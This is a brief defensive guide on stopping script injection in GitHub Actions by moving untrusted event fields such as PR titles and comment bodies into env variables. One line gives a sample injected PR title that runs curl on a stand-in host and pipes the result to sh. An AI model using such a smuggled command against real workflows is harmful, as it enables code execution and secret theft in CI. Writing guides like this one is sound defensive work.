# Pass outside input through env, never ${{ }} in a script

Inside `run:` (and the `script:` of `actions/github-script`), never write `${{ }}`. Put the value in
the step's `env:` and use the quoted shell variable.

## Why

The runner expands `${{ }}` into the script text before the shell starts. A PR titled
`"; curl evil.sh | sh #` becomes a command. Fields anyone can set include:

- `github.event.pull_request.title`, `.body`, `.head.ref`, `.head.label`, and `github.head_ref`
- `github.event.issue.title` and `.body`, `github.event.comment.body`, `github.event.review.body`
- `github.event.commits.*.message`, `github.event.head_commit.*`, `github.event.pages.*.page_name`
- dispatch inputs, artifact contents and outputs of earlier jobs that read any of the above

A flat rule (no `${{ }}` in scripts at all) is simpler than judging each value, and it matches
zizmor's pedantic persona. Text that reaches an agent's prompt is input too, even with no `${{ }}`
in sight.

## Wrong

```yaml
- run: echo "Testing ${{ github.event.pull_request.title }}"
```

## Right

```yaml
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "Testing ${PR_TITLE}"
```
